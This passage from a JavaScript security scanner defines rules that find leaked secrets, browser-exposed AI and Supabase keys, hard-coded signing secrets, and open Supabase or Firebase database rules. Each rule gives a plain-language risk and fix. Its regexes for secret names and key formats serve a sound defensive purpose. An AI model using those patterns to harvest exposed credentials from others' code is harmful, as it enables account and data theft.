      const localHost = /^(?:localhost|127\.0\.0\.1|0\.0\.0\.0|::1|db|database|postgres|postgresql|mysql|mariadb|mongo|mongodb|redis|rabbitmq|host|hostname|host\.docker\.internal|[\w-]+-db|[\w.-]+\.(?:local|internal)|(?:[\w-]+\.)*example\.(?:com|org|net))$/i;
      const out = [];
      for (const f of files) {
        // A committed .env file is the env-file-committed finding.
        if (NOT_SHIPPED.test(f.path) || /\.md$/i.test(f.path) || /(^|\/)\.env/.test(f.path)) continue;
        for (const hit of findAll(f, connection, CODE.test(f.path) ? codeOf(f) : f.text)) {
          const [, kind, , password, host] = hit.match;
          if (standIn.test(password) || localHost.test(host)) continue;
          out.push({ file: hit.file, line: hit.line, detail: `A ${kind.replace(/\+srv$/, '')} connection string with its password written in. Value hidden.` });
        }
      }
      return out;
    },
  },
  {
    id: 'env-file-committed',
    severity: 1,
    title: 'Your .env file is committed',
    forecast: 'Every secret in that file is now in your git history, including every fork and clone of it.',
    fix: 'Add .env to .gitignore, run git rm --cached on the file, and rotate every value it contained. Deleting the file later does not remove it from history.',
    run({ tracked, files }) {
      // [ \t] and not \s around "=", so an empty value never borrows the next line as its value.
      const assignment = /^[ \t]*(?:export[ \t]+)?([A-Za-z_][A-Za-z0-9_]*)[ \t]*=[ \t]*['"]?([^\s'"#]*)/gm;
      const secretName = /SECRET|PASSWORD|PASSWD|TOKEN|PRIVATE|API_?KEY|SERVICE_ROLE|DATABASE_URL/i;
      const publicName = /^(?:NEXT_PUBLIC_|VITE_|REACT_APP_|EXPO_PUBLIC_)/;
      // Settings that only describe a secret, such as SESSION_TOKEN_TTL or API_KEY_HEADER.
      const settingName = /_(?:TTL|HEADER|NAME|URL_PATH|PATH|MIN_LENGTH|LENGTH|EXPIRY|TIMEOUT|LIMIT)$/i;
      const placeholder = /^(?:your|change|replace|xxx|placeholder|example|<|\$\{|\$[A-Z_]+$|file:)|localhost|127\.0\.0\.1/i;
      // A connection string carrying user:password@, whatever the variable is called.
      const credsUrl = /^[a-z][a-z0-9+.-]*:\/\/[^\s:@/]+:[^\s@]{4,}@/i;
      const dummy = /test|dummy|fake|example|placeholder/i;
      const out = [];
      for (const f of files) {
        // .env, .env.local, and two-part names such as .env.production.local and .env.development.local.
        if (!tracked.includes(f.path) || !/(^|\/)\.env(\.[a-z]+)*$/i.test(f.path) || NOT_SHIPPED.test(f.path)) continue;
        const values = [];
        for (const m of f.text.matchAll(assignment)) {
          const [, name, value] = m;
          if (!value || publicName.test(name) || placeholder.test(value)) continue;
          const named = secretName.test(name) && !settingName.test(name) && value.length >= 8 && !/^\d+$/.test(value);
          if (named || credsUrl.test(value)) values.push({ value, line: lineOf(f.text, m.index) });
        }
        // A .env.test or .env.ci (or .env.test.local) holding only dummy values is a template for CI, not a leak.
        if (/(^|\/)\.env\.(test|ci)(\.local)?$/i.test(f.path) && values.every((v) => dummy.test(v.value))) continue;
        if (values.length) out.push({ file: f.path, line: values[0].line, detail: 'This file is tracked by git and holds a secret.' });
      }
      return out;
    },
  },
  {
    id: 'public-env-secret',
    severity: 1,
    title: 'A server secret has a browser-visible name',
    forecast: 'Your build tool copies it into the JavaScript every visitor downloads, where anyone can read it.',
    fix: 'Rename this variable without the public prefix, and move the call that needs it into a server route or edge function.',
    run({ files }) {
      // Providers whose keys spend money or reach data. Short names only count as a whole part of the
      // variable name, so VITE_FALLBACK_KEY is not a fal.ai key and VITE_EXAMPLE_KEY not an Exa key.
      const providers = [
        'OPENAI|ANTHROPIC|GEMINI|GOOGLE_AI|GROQ|MISTRAL|COHERE|RESEND|SENDGRID|TWILIO|STRIPE_SECRET|REPLICATE|PERPLEXITY|DEEPSEEK|ELEVENLABS|TOGETHER|FIREWORKS',
        'OPENROUTER|HUGGING_?FACE|AIRTABLE|NOTION|GITHUB|MAILCHIMP|BREVO|SENDINBLUE|POSTMARK|MAILGUN|PINECONE|ASSEMBLYAI|DEEPGRAM|STABILITY|RUNWAY',
        'UPSTASH_REDIS_REST|SUPABASE_SERVICE|PLAID|SHOPIFY_ADMIN|TELEGRAM_BOT|DISCORD_BOT|SLACK_BOT|VERCEL|CLOUDFLARE_API|LANGSMITH|SERPAPI|FIRECRAWL|TAVILY|APIFY|LOVABLE',
        '(?<=_)(?:XAI|GROK|HF|EXA|FAL)(?=_)',
      ].join('|');
      const regex = new RegExp(`\\b(?:VITE|NEXT_PUBLIC|REACT_APP|EXPO_PUBLIC)_[A-Z0-9_]*(?:SECRET|SERVICE_ROLE|PRIVATE|PASSWORD|(?:${providers})[A-Z0-9_]*(?:KEY|TOKEN))[A-Z0-9_]*\\b`);
      // Names that hold a setting about a secret, not the secret: lengths, limits, URLs, flags.
      const setting = /_(?:LENGTH|LIMIT|URL|PATH|BETA|ENABLED|MODE|FLAG|MIN|MAX|COUNT|TTL)$/;
      // A provider's public key keeps its word: REACT_APP_PLAID_PUBLIC_KEY, NEXT_PUBLIC_SUPABASE_ANON_KEY.
      const publicByName = (name) => /_(?:PUBLIC|PUBLISHABLE|ANON)(?:_|$)/.test(name.replace(/^(?:VITE|NEXT_PUBLIC|REACT_APP|EXPO_PUBLIC)/, ''));
      return files
        .filter((f) => !NOT_SHIPPED.test(f.path) && (CODE.test(f.path) || /(^|\/)\.env/.test(f.path)))
        .flatMap((f) => findAll(f, regex, CODE.test(f.path) ? codeOf(f) : f.text))
        .filter((h) => !setting.test(h.match[0]) && !(publicByName(h.match[0]) && !/SECRET|SERVICE_ROLE|PRIVATE|PASSWORD/.test(h.match[0])))
        .map((h) => ({ file: h.file, line: h.line, detail: `${h.match[0]} is exposed to the browser.` }));
    },
  },
  {
    id: 'bundle-config-secret',
    severity: 1,
    title: 'Your build copies a server secret into the app',
    forecast: 'The build writes the key into the JavaScript or app bundle that every visitor downloads, where anyone can read it and spend on your account.',
    fix: 'Remove this entry from the build config. Call the provider from a server route or edge function that holds the key, and have the app call that route instead.',
    run({ files, deps }) {
      const depsOf = depsFinder(files, deps);
      const out = [];
      // Each key: value pair of the object that opens at index, with the line it starts on.
      const entries = (text, index) => {
        const b = balanced(text, index);
        if (!b) return [];
        return splitTopLevel(b.body).flatMap((part) => {
          const kv = part.text.match(/^\s*(?:(['"`])([^'"`]+)\1|([\w$.]+))\s*:\s*([\s\S]+?)\s*$/);
          if (!kv) return [];
          const lead = part.text.length - part.text.trimStart().length;
          return [{ key: kv[2] ?? kv[3], value: kv[4], line: lineOf(text, b.start + part.offset + lead) }];
        });
      };
      const knownKey = (value) => SECRET_PATTERNS.some(([, regex]) => regex.test(value));
      for (const f of files) {
        if (NOT_SHIPPED.test(f.path)) continue;

        // Vite's define replaces names in browser code with the values given here, at build time.
        if (/(^|\/)vite\.config\.(c|m)?(j|t)s$/.test(f.path)) {
          const text = codeOf(f);
          // Where values come from, and which names each one holds. process.env holds every variable.
          // loadEnv(mode, root) holds only VITE_ names; a third argument sets the prefixes, and '' means every variable.
          const loaded = new Map([['process.env', null]]);
          for (const m of text.matchAll(/(?:const|let|var)\s+(\w+)\s*=\s*loadEnv\s*\(/g)) {
            const args = balanced(text, m.index + m[0].length - 1, '(', ')')?.body ?? '';
            const third = splitTopLevel(args)[2]?.text ?? "'VITE_'";
            const prefixes = [...third.matchAll(/['"`]([^'"`]*)['"`]/g)].map((x) => x[1]);
            loaded.set(m[1], prefixes.includes('') ? null : prefixes);
          }
          const holds = (source, name) => {
            const prefixes = loaded.get(source);
            return prefixes === null || prefixes.some((p) => name.startsWith(p));
          };
          const sources = [...loaded.keys()].map((s) => s.replace('.', '\\.')).join('|');
          for (const m of text.matchAll(/\bdefine\s*:\s*\{/g)) {
            for (const e of entries(text, m.index + m[0].length - 1)) {
              // 'import.meta.env.VITE_OPENAI_SECRET_KEY': … is already public-env-secret's finding on the same line.
              if (/\b(?:VITE|NEXT_PUBLIC|REACT_APP|EXPO_PUBLIC)_\w*(?:SECRET|SERVICE_ROLE|PRIVATE|PASSWORD|KEY|TOKEN)/.test(e.key)) continue;
              const dump = e.value.trim().match(new RegExp(`^(?:JSON\\.stringify\\(\\s*)?(${sources})\\s*\\)?$`));
              const whole = Boolean(dump && loaded.get(dump[1]) === null);
              const names = [...e.value.matchAll(new RegExp(`(?<![\\w.$])(${sources})(?:\\.(\\w+)|\\[\\s*['"](\\w+)['"]\\s*\\])`, 'g'))]
                .map((x) => ({ source: x[1], name: x[2] ?? x[3] }))
                .filter((x) => holds(x.source, x.name))
                .map((x) => x.name);
              const secret = names.filter(isSecretName);
              if (whole) out.push({ file: f.path, line: e.line, detail: 'define writes the whole environment, every secret in it, into the browser bundle.' });
              else if (secret.length) out.push({ file: f.path, line: e.line, detail: `define writes ${secret.join(', ')} into the browser bundle.` });
            }
          }
        }

        // Expo's extra is read at run time from the app bundle on every phone.
        if (/(^|\/)app\.config\.(c|m)?(j|t)s$|(^|\/)app\.json$/.test(f.path)) {
          const text = CODE.test(f.path) ? codeOf(f) : f.text;
          for (const m of text.matchAll(/["']?extra["']?\s*:\s*\{/g)) {
            for (const e of entries(text, m.index + m[0].length - 1)) {
              const env = e.value.match(/^process\.env(?:\.(\w+)|\[\s*['"](\w+)['"]\s*\])/);
              const envName = env ? env[1] ?? env[2] : '';
              const literal = STRING_LITERAL.test(e.value) && literalValue(e.value).length >= 16;
              if (!env && !literal) continue;
              if (/^EXPO_PUBLIC_/.test(envName) || (literal && knownKey(e.value))) continue; // reported by public-env-secret or secret-in-code
              if (!isSecretName(e.key) && !(envName && isSecretName(envName))) continue;
              if (/(?:^|_)(?:PUBLIC|PUBLISHABLE|ANON|EAS|PROJECT_ID|URL|DSN)(?:_|$)/.test(snake(e.key))) continue;
              out.push({ file: f.path, line: e.line, detail: `extra.${e.key} ships inside the app, where anyone can read it.` });
            }
          }
        }

        // next.config env writes each value into every bundle whose code reads process.env.NAME, the browser's included.
        if (/(^|\/)next\.config\.(c|m)?(j|t)s$/.test(f.path)) {
          const text = codeOf(f);
          for (const m of text.matchAll(/\benv\s*:\s*\{/g)) {
            for (const e of entries(text, m.index + m[0].length - 1)) {
              const env = e.value.match(/^process\.env(?:\.(\w+)|\[\s*['"](\w+)['"]\s*\])/);
              if (!env || /^NEXT_PUBLIC_/.test(e.key) || !(isSecretName(e.key) || isSecretName(env[1] ?? env[2]))) continue;
              const read = new RegExp(`process\\.env\\.${e.key}\\b`);
              const reader = files.find((g) => isBrowserFile(g, depsOf(g.path)) && read.test(codeOf(g)));
              if (reader) out.push({ file: f.path, line: e.line, detail: `next.config env puts ${e.key} into the JavaScript bundle, and browser code reads it (${reader.path}).` });
            }
          }
        }
      }
      return out;
    },
  },
  {
    id: 'ai-key-in-browser',
    severity: 1,
    title: 'Your AI key runs in the browser',
    forecast: 'A stranger copies your key from the network tab and spends your credit on their own project.',
    fix: 'Remove dangerouslyAllowBrowser. Create a server route that holds the key, checks who is asking, and calls the AI provider for the browser.',
    run({ files }) {
      const out = [];
      for (const f of files) {
        if (!(CODE.test(f.path) || /\.html?$/i.test(f.path)) || NOT_SHIPPED.test(f.path)) continue;
        const text = codeOf(f);
        // A bring-your-own-key page: the visitor types their own key into a field, and the file holds no key of yours
        // (no environment variable, no literal key, no imported key constant). It spends the visitor's credit, not yours.
        // A key read from localStorage alone does not count: nothing shows who put it there.
        const visitorKey =
          /(?:getElementById|querySelector)\(\s*['"`][^'"`]*key[^'"`]*['"`]\s*\)|\bprompt\([^)]*key|\[\s*\w*[Kk]ey\s*,\s*set\w*\s*\]\s*=\s*useState\(|\b\w*[Kk]ey\s*=\s*ref\(/i.test(text);
        const ownKey =
          /\b(?:process\.env|import\.meta\.env|Deno\.env)\b/.test(text) ||
          PUBLIC_PREFIX.test(text) ||
          /\bsk-(?:ant-|proj-)?[A-Za-z0-9_-]{20,}/.test(f.text) ||
          /import\s*\{[^}]*\b\w*(?:KEY|[Kk]ey)\b[^}]*\}\s*from/.test(text);
        if (visitorKey && !ownKey) continue;
        // Any value but false turns it on: true, a window check, or a constant that is not set to false.
        for (const hit of findAll(f, /dangerouslyAllowBrowser\s*:\s*(?!false\b)([A-Za-z_$][\w$]*|[^\s,}])/, text)) {
          const name = hit.match[1];
          if (/^[A-Za-z_$][\w$]*$/.test(name) && name !== 'true' && new RegExp(`\\b${name}\\s*=\\s*false\\b`).test(text)) continue;
          out.push({ file: hit.file, line: hit.line, detail: 'The SDK is told to run in the browser with your key.' });
        }
        if (SERVER_PATH.test(f.path) || USE_SERVER.test(f.text)) continue;
        // The header name as a quoted header key, the way a request sends it.
        const direct = findAll(f, /['"`]anthropic-dangerous-direct-browser-access['"`]/, text)[0];
        const rawCall = findAll(f, /api\.(?:openai|anthropic)\.com/, text)[0];
        // Other paid AI APIs: OpenRouter, Groq, Gemini's REST API, the Lovable AI gateway and more.
        const otherCall = findAll(f, /api\.(?:groq\.com|mistral\.ai|deepseek\.com|x\.ai|perplexity\.ai|together\.(?:xyz|ai)|fireworks\.ai|replicate\.com|elevenlabs\.io|stability\.ai)|openrouter\.ai\/api|generativelanguage\.googleapis\.com|ai\.gateway\.lovable\.dev/, text)[0];
        // An Expo app reads its config (extra) at run time, and that config ships inside the app.
        const appConfigKey = /expoConfig\??\.extra|Constants\.manifest/.test(text);
        const publicKeyName = /\b(?:VITE|NEXT_PUBLIC|REACT_APP|EXPO_PUBLIC)_\w*(?:KEY|TOKEN|SECRET)/.test(text);
        if (direct) out.push({ file: f.path, line: direct.line, detail: 'Calls the AI API straight from the browser.' });
        else if (rawCall && PUBLIC_PREFIX.test(text)) out.push({ file: f.path, line: rawCall.line, detail: 'Calls the AI API from browser code with a key from a public variable.' });
        else if ((rawCall || otherCall) && appConfigKey) out.push({ file: f.path, line: (rawCall ?? otherCall).line, detail: 'Calls the AI API from app code with a key from the app config, which ships inside the app.' });
        else if (otherCall && publicKeyName) out.push({ file: f.path, line: otherCall.line, detail: 'Calls an AI API from browser code with a key from a public variable.' });
      }
      return out;
    },
  },
  {
    id: 'supabase-admin-in-browser',
    severity: 1,
    title: 'Browser code uses the Supabase admin key',
    forecast: 'Anyone who opens dev tools can read the key, then read, change or delete every row and every user account. No row level security policy applies to it.',
    fix: 'Move this call to a server route or an edge function that checks the caller is an admin, and use the service role key only there. The browser keeps only the publishable (anon) key.',
    run({ files, deps }) {
      const depsOf = depsFinder(files, deps);
      const adminKey = /SERVICE_ROLE|SERVICE_KEY|SECRET_KEY|service_?role|serviceRole|serviceKey|sb_secret_/;
      const out = [];
      for (const f of files) {
        // Deno.env only exists on the server: that file is an edge function, whatever its folder.
        if (!isBrowserFile(f, depsOf(f.path)) || /Deno\.env/.test(f.text)) continue;
        const text = codeOf(f);
        if (!/supabase/i.test(text)) continue;
        // Names that hold the admin key: const key = import.meta.env.VITE_SUPABASE_SERVICE_ROLE_KEY.
        const keyNames = [...text.matchAll(/(?:const|let|var)\s+(\w+)\s*=\s*([^;\n]+)/g)].filter((m) => adminKey.test(m[2])).map((m) => m[1]);
        for (const m of text.matchAll(/\bcreateClient\s*(?:<[^>()]*>)?\s*\(/g)) {
          const args = balanced(text, m.index + m[0].length - 1, '(', ')')?.body ?? '';
          if (adminKey.test(args) || keyNames.some((n) => new RegExp(`\\b${n}\\b`).test(args))) {
            out.push({ file: f.path, line: lineOf(text, m.index), detail: 'A Supabase client is made with the service role key in code that runs in the browser.' });
          }
        }
        for (const hit of findAll(f, /\.auth\.admin\.(?:deleteUser|listUsers|createUser|updateUserById|inviteUserByEmail|generateLink|getUserById|signOut)\s*\(/, text)) {
          out.push({ file: hit.file, line: hit.line, detail: 'Browser code calls supabase.auth.admin, which only works with the service role key, so that key has to be in the browser too.' });
        }
      }
      return out;
    },
  },
  {
    id: 'signing-secret-fallback',
    severity: 1,
    title: 'Your login secret has a fallback written in the code',
    forecast: 'If the variable is missing where the app runs, the value written in the code is used instead, and anyone who reads the code can sign a login token or session cookie for any account.',
    fix: 'Remove the fallback. Read the secret only from the environment, and stop the server at start-up when it is missing.',
    run({ files, deps }) {
      const depsOf = depsFinder(files, deps);
      // Names of secrets that sign or encrypt logins, sessions and cookies. Public-prefixed names are never secrets.
      const SIGNING = /^(?:[A-Z0-9]+_)*(?:(?:JWT|SESSION|COOKIE|AUTH|NEXTAUTH|BETTER_AUTH|SIGNING|ENCRYPTION|HMAC|CSRF|APP|TOKEN|FLASK|DJANGO)_SECRET(?:_KEY)?|(?:JWT|SIGNING|ENCRYPTION|HMAC)_(?:PRIVATE_)?KEY)$|^SECRET(?:_KEY)?$/;
      const signing = (name) => SIGNING.test(snake(name)) && !/^(?:VITE|NEXT_PUBLIC|REACT_APP|EXPO_PUBLIC|PUBLIC)_/.test(name);
      // A fixed string of four characters or more. A template string that fills in ${…}, such as `sg_${randomHex(24)}`,
      // is made at run time and is not written in.
      const literal = String.raw`(?:'[^'\n]{4,}'|"[^"\n]{4,}"|\`[^\`$\n]{4,}\`)`;
      // The literal itself, with no environment variable at all.
      const written = {
        title: 'Your login secret is written in the code',
        forecast: 'Anyone who reads the code can sign a login token or session cookie for any account.',
        fix: 'Generate a new long random secret, keep it in a server environment variable, read it from there, and stop the server at start-up when it is missing.',
      };
      const envRead = new RegExp(String.raw`(?:process\.env\.(\w+)|process\.env\[\s*['"](\w+)['"]\s*\]|import\.meta\.env\.(\w+)|Deno\.env\.get\(\s*['"](\w+)['"]\s*\)|Bun\.env\.(\w+))\s*(?:\|\||\?\?)\s*${literal}`, 'g');
      const pyFallback = new RegExp(String.raw`\b(?:os\.environ\.get|os\.getenv|os\.environ\.setdefault)\(\s*['"](\w+)['"]\s*,\s*(['"])([^'"\n]{4,})\2\s*\)`, 'g');
      const out = [];
      for (const f of files) {
        if (!CODE.test(f.path) || NOT_SHIPPED.test(f.path)) continue;
        const text = codeOf(f);
        // Only matches that start in code count: the same words inside a string are a message or a doc, not a fallback.
        const code = blankStrings(text);
        const push = (index, detail, extra = {}) => {
          if (code[index] === text[index]) out.push({ file: f.path, line: lineOf(text, index), detail, ...extra });
        };
        if (/\.py$/.test(f.path)) {
          for (const m of text.matchAll(pyFallback)) if (signing(m[1])) push(m.index, `${m[1]} falls back to a value written in the code.`);
          // Flask's secret_key and Django's SECRET_KEY set to a literal. Settings files for development are left alone.
          if (/(^|\/)(?:dev|development|local|test)(?:_settings)?\.py$|(^|\/)settings\/(?:dev|development|local|test)\.py$/.test(f.path)) continue;
          const direct = /\b(?:app\.secret_key|app\.config\[\s*['"](?:SECRET_KEY|JWT_SECRET_KEY)['"]\s*\]|SECRET_KEY|JWT_SECRET(?:_KEY)?)\s*=\s*(['"])([^'"\n]{4,})\1/g;
          for (const m of text.matchAll(direct)) push(m.index, 'The secret that signs logins and sessions is written in the code.', written);
          continue;
        }
        for (const m of text.matchAll(envRead)) {
          const name = m[1] ?? m[2] ?? m[3] ?? m[4] ?? m[5];
          if (!signing(name)) continue;
          // A start-up check that stops the server when the variable is missing means the fallback never runs.
          const guarded = new RegExp(String.raw`if\s*\([^)]*!\s*(?:process\.env\.${name}|process\.env\[\s*['"]${name}['"]\s*\]|Deno\.env\.get\(\s*['"]${name}['"]\s*\))[^)]*\)\s*\{?\s*(?:throw|process\.exit|Deno\.exit)|\bassert\w*\(\s*process\.env\.${name}\b`).test(text);
          if (!guarded) push(m.index, `${name} falls back to a value written in the code.`);
        }
        // jwt.sign(payload, 'secret') and jwt.verify(token, 'secret'), and hono/jwt's sign and verify.
        const honoJwt = /from\s*['"]hono\/jwt['"]/.test(text);
        for (const m of text.matchAll(honoJwt ? /(?:\b(?:jwt|jsonwebtoken|JWT)\.|(?<![\w$.]))(sign|verify)\s*\(/g : /\b(?:jwt|jsonwebtoken|JWT)\.(sign|verify)\s*\(/g)) {
          const arg = splitTopLevel(balanced(text, m.index + m[0].length - 1, '(', ')')?.body ?? '')[1]?.text;
          if (arg && STRING_LITERAL.test(arg) && literalValue(arg).length >= 3) push(m.index, `${m[1]}() uses a secret written in the code.`, written);
        }
        // jose: new TextEncoder().encode('secret') as the signing key.
        if (/from\s*['"]jose['"]|\bjwtVerify\b|\bSignJWT\b/.test(text)) {
          for (const m of text.matchAll(new RegExp(String.raw`new\s+TextEncoder\(\s*\)\.encode\(\s*${literal}\s*\)`, 'g'))) push(m.index, 'The key that signs tokens is written in the code.', written);
        }
        // Session, cookie and auth library options: secret: 'keyboard cat', keys: ['…'], iron-session's password: '…'.
        const option = new RegExp(String.raw`\b(?:secret|password)\s*:\s*${literal}|\bkeys\s*:\s*\[\s*${literal}`);
        for (const m of text.matchAll(/\b(?:session|cookieSession|expressSession|NextAuth|betterAuth|getIronSession|ironSession|withIronSession\w*|sealData|unsealData|jwt|expressjwt|expressJwt)\s*\(/g)) {
          const args = balanced(text, m.index + m[0].length - 1, '(', ')')?.body ?? '';
          if (option.test(args)) push(m.index, 'A session or login secret is written in the code.', written);
        }
        // iron-session's options object, kept apart: { cookieName: '…', password: 'complex_password_…' }.
        if (/\bcookieName\s*:/.test(text)) {
          const hit = text.match(new RegExp(String.raw`\bpassword\s*:\s*${literal}`));
          if (hit) push(hit.index, 'The password that seals session cookies is written in the code.', written);
        }
        for (const m of text.matchAll(new RegExp(String.raw`\bcookieParser\(\s*${literal}`, 'g'))) push(m.index, 'cookieParser signs cookies with a secret written in the code.', written);
        // const JWT_SECRET = 'my-secret' in server code. A bare SECRET counts only where the file signs tokens or sessions.
        if (isBrowserFile(f, depsOf(f.path))) continue;
        const signsHere = /\bjwt\b|jsonwebtoken|\bjose\b|session|next-auth|better-auth/i.test(text);
        for (const m of text.matchAll(new RegExp(String.raw`(?:const|let|var)\s+(\w+)\s*(?::\s*string)?\s*=\s*${literal}\s*[;\n]`, 'g'))) {
          if (signing(m[1]) && (signsHere || !/^SECRET(?:_KEY)?$/.test(snake(m[1])))) push(m.index, `${m[1]} is written in the code.`, written);
        }
      }
      return out;
    },
  },
  {
    id: 'rls-missing',
    severity: 1,
    title: 'A database table has no row level security',
    forecast: 'Anyone with your public Supabase key can read this table. That key ships in your JavaScript.',
    fix: 'Add "alter table <name> enable row level security;" in a new migration, then write a policy that limits each row to its owner.',
    run({ sql: allSql, usesSupabase }) {
      if (!usesSupabase) return [];
      const sql = allSql.filter((f) => !NOT_SHIPPED.test(f.path)).sort((a, b) => a.path.localeCompare(b.path));
      // Migrations run in order, and a later one can lock, rename or drop a table. What is left at the end counts:
      // the last enable or disable wins, a renamed table keeps its history, and a dropped table is gone.
      const created = new Map(); // table -> every place it was created
      const enabled = new Map();
      const statement = /create\s+table\s+(?:if\s+not\s+exists\s+)?([\w."]+)|alter\s+table\s+(?:if\s+exists\s+)?(?:only\s+)?([\w."]+)\s+(enable|disable)\s+row\s+level\s+security|alter\s+table\s+(?:if\s+exists\s+)?(?:only\s+)?([\w."]+)\s+rename\s+to\s+([\w."]+)|drop\s+table\s+(?:if\s+exists\s+)?([\w."]+(?:\s*,\s*[\w."]+)*)/gi;
      const move = (map, from, to) => {
        if (!map.has(from)) return;
        map.set(to, map.get(from));
        map.delete(from);
      };
      for (const f of sql) {
        const text = codeOf(f);
        for (const m of text.matchAll(statement)) {
          if (m[1]) {
            const raw = m[1].replace(/"/g, '').toLowerCase();
            if (raw.includes('.') && !raw.startsWith('public.')) continue;
            const name = tableName(m[1]);
            created.set(name, [...(created.get(name) ?? []), { file: f.path, line: lineOf(text, m.index) }]);
          } else if (m[2]) enabled.set(tableName(m[2]), m[3].toLowerCase() === 'enable');
          else if (m[4]) {
            move(created, tableName(m[4]), tableName(m[5]));
            move(enabled, tableName(m[4]), tableName(m[5]));
          } else {
            for (const t of m[6].split(',')) {
              created.delete(tableName(t.trim()));
              enabled.delete(tableName(t.trim()));
            }
          }
        }
      }
      const out = [];
      for (const [name, places] of created) {
        if (!enabled.get(name)) for (const p of places) out.push({ ...p, detail: `Table ${name} is created without row level security.` });
      }
      return out;
    },
  },
  {
    id: 'rls-open-write',
    severity: 1,
    title: 'A database policy lets anyone write',
    forecast: 'Row level security is on, but this policy says yes to everyone, so a stranger can edit or delete your data.',
    fix: 'Replace true with a real condition, such as auth.uid() = user_id, on both the using and with check clauses.',
    run({ sql, files, usesSupabase }) {
      if (!usesSupabase) return [];
      const out = [];
      // Policies live in .sql migrations, and sometimes in sql`…` strings inside a TypeScript migration.
      const sources = [...sql, ...files.filter((f) => /\.(c|m)?(j|t)s$/.test(f.path) && /create\s+policy/i.test(f.text))];
      for (const f of sources.filter((file) => !NOT_SHIPPED.test(file.path))) {
        for (const hit of findAll(f, /create\s+policy[\s\S]*?;/i, codeOf(f))) {
          const stmt = hit.match[0];
          const isRead = /\bfor\s+select\b/i.test(stmt);
          const open = /(using|with\s+check)\s*\(+\s*(?:true|1\s*=\s*1)\s*\)+/i.test(stmt);
          // service_role and supabase_admin skip row level security anyway. A dump quotes the name: TO "service_role".
          const staffOnly = /\bto\s+"?(?:service_role|supabase_admin)"?(?![\w"])/i.test(stmt);
          if (!open || isRead || staffOnly) continue;
          // Letting anyone add a row to a waitlist or contact form table is what the form is for. Only adding is open,
          // so it is the milder finding. The policy's name, in quotes, can hold any words, so it is skipped first.
          const table = stmt.match(/create\s+policy\s+(?:"[^"]*"|\w+)\s+on\s+([\w."]+)/i)?.[1] ?? '';
          if (/\bfor\s+insert\b/i.test(stmt) && isFormTable(tableName(table))) {
            out.push({ file: hit.file, line: hit.line, detail: `Anyone can add rows to ${tableName(table)}. Only adding is open, which a public form needs, so this is the milder case.`, ...FORM_INSERT });
          } else out.push({ file: hit.file, line: hit.line, detail: 'This write policy has a condition that is always true.' });
        }
      }
      return out;
    },
  },
  {
    id: 'firebase-open-rules',
    severity: 1,
    title: 'Your Firebase rules let anyone in',
    forecast: 'Anyone can point a script at your Firebase project and read, change or delete the data, signed in or not. Attackers scan for projects left open like this.',
    fix: 'Replace the rule with a condition on the signed-in user, such as allow read, write: if request.auth != null && request.auth.uid == userId; then deploy it with firebase deploy --only firestore:rules,storage.',
    run({ files }) {
      const out = [];
      const always = (cond) => /^\(*\s*true\s*\)*$/.test(cond);
      // Test mode: the rule Firebase writes for a new project, open to everyone until a date.
      const testMode = (cond) => /^\(*\s*request\.time\s*<\s*timestamp\.date\([^)]*\)\s*\)*$/.test(cond);
      for (const f of files) {
        if (NOT_SHIPPED.test(f.path)) continue;
        if (/\.rules$/i.test(f.path) && /service\s+(?:cloud\.firestore|firebase\.storage)/.test(f.text)) {
          // The rules language has JavaScript comments.
          const text = stripComments(f.text, 'firestore.rules.js');
          const what = /service\s+firebase\.storage/.test(text) ? 'file' : 'document';
          const stack = [];
          for (const m of text.matchAll(/match\s+(\/(?:[^\s{]|\{[^}\s]*\})*)\s*\{|\{|\}|allow\s+([a-z,\s]+?)\s*(?::\s*if\s+([^;]*))?;/gi)) {
            if (m[1] !== undefined) stack.push(m[1]);
            else if (m[0] === '{') stack.push(null);
            else if (m[0] === '}') stack.pop();
            else if (m[2]) {
              // allow read; with no condition at all lets everyone in.
              const cond = (m[3] ?? 'true').trim();
              const timed = testMode(cond);
              if (!always(cond) && !timed) continue;
              const perms = m[2].split(/[\s,]+/).filter(Boolean);
              const path = stack.filter(Boolean).join('');
              const where = path.replace(/^\/databases\/\{\w+\}\/documents|^\/b\/\{\w+\}\/o/, '') || '/';
              const writes = perms.some((p) => /^(?:write|create|update|delete)$/.test(p));
              // Everything: a wildcard right under the root, such as /{document=**}. A wildcard under /public/ is one folder.
              const everything = /^\/\{\w+=\*\*\}$/.test(where);
              // A public read of one collection or folder, such as a product catalogue, is a choice. Reading everything is not.
              if (!writes && !everything) continue;
              const line = lineOf(text, m.index);
              const collection = path.split('/').filter((s) => s && !s.startsWith('{')).pop() ?? '';
              if (!timed && perms.every((p) => p === 'create') && isFormTable(collection)) {
                out.push({ file: f.path, line, detail: `${where}: anyone can add ${what}s. Only adding is open, which a public form needs, so this is the milder case.`, ...FORM_INSERT });
              } else if (timed) out.push({ file: f.path, line, detail: `${where}: a test-mode rule. Anyone can read and change every ${what} until the date in it.` });
              else if (writes) out.push({ file: f.path, line, detail: `${where}: anyone, signed in or not, can ${perms.every((p) => p === 'create') ? 'add' : 'change or delete'} ${what}s here.` });
              else out.push({ file: f.path, line, detail: `${where}: anyone can read every ${what}.` });
            }
          }
        }
        // The Realtime Database: ".write": true anywhere, or ".read": true for the whole database.
        if (/(^|\/)database\.rules\.json$/.test(f.path)) {
          const open = String.raw`\s*:\s*(?:true|"true"|"now\s*<\s*\d+")`;
          for (const hit of findAll(f, new RegExp(String.raw`"\.write"${open}`))) out.push({ file: f.path, line: hit.line, detail: 'Anyone, signed in or not, can write here.' });
          let rootRead = false;
          try {
            const rules = JSON.parse(f.text).rules ?? {};
            rootRead = [true, 'true'].includes(rules['.read']) || /^now\s*<\s*\d+$/.test(String(rules['.read']));
          } catch {
            rootRead = new RegExp(String.raw`"rules"\s*:\s*\{\s*"\.read"${open}`).test(f.text);
          }
          const read = rootRead && findAll(f, new RegExp(String.raw`"\.read"${open}`))[0];
          if (read) out.push({ file: f.path, line: read.line, detail: 'Anyone can read the whole database.' });
        }
      }
      // Two open rules on one line, such as {".read": true, ".write": true} or allow read; allow write;, are one
      // problem in one place, so they are reported once. The more serious case is kept and the details are joined.
      const byLine = new Map();
      for (const hit of out) {
        const key = `${hit.file}\n${hit.line}`;
        const prev = byLine.get(key);
        if (!prev) { byLine.set(key, hit); continue; }
        const [keep, other] = (hit.severity ?? 1) < (prev.severity ?? 1) ? [hit, prev] : [prev, hit];
        const where = keep.detail.match(/^\S+: /)?.[0];
        let more = where && other.detail.startsWith(where) ? other.detail.slice(where.length) : other.detail;
        more = more[0].toUpperCase() + more.slice(1);
        byLine.set(key, { ...keep, detail: `${keep.detail} ${more}` });
      }
      return [...byLine.values()];
    },
  },
  {
    id: 'stripe-webhook-unverified',
    severity: 1,
